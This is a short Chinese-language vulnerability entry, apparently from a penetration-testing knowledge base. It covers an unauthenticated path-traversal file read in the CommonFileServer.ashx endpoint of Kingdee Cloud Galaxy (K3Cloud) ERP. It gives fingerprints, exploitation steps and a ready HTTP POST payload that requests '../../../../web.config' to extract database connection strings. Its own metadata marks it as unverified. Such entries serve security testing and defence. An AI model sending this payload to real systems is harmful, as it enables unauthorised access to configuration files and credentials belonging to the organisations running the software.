---
title: 金蝶云星空 CommonFileServer 任意文件读取
severity: high
product: kingdee
versions: 云星空, K3Cloud
ports: 80, 8080
keywords: KINGDEE-CLOUD-FILE-READ, file_read, 无需认证, 国产, erp, 金蝶, Kingdee, K3Cloud, CommonFileServer, kingdee
entry: 确认目标为金蝶云星空/K3Cloud，访问 /K3Cloud/ 确认指纹
verified: false
sources: WgpSec AboutSecurity · Vuln/web/kingdee/KINGDEE-CLOUD-FILE-READ.md
---

## 指纹

- 金蝶
- Kingdee
- K3Cloud
- CommonFileServer

## 漏洞描述

金蝶云星空 CommonFileServer.ashx 接口存在路径穿越文件读取漏洞，可读取 web.config 等敏感配置文件。

## 影响版本

- 云星空
- K3Cloud

## 前置条件

- 无需认证，目标开放 `/K3Cloud/CommonFileServer.ashx` 接口

## 利用步骤

1. 确认目标为金蝶云星空/K3Cloud，访问 `/K3Cloud/` 确认指纹
2. 向 `CommonFileServer.ashx` 发送 POST 请求，通过 `filePath` 参数路径穿越读取敏感文件
3. 检查响应内容中是否包含 `web.config` 数据库连接串等敏感信息

## Payload

```http
POST /K3Cloud/CommonFileServer.ashx HTTP/1.1
Host: target
Content-Type: application/json

{"filePath":"../../../../web.config","action":"download"}
```

## 验证方法

响应中包含 web.config 文件内容（数据库连接串等）。

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/kingdee/KINGDEE-CLOUD-FILE-READ.md`
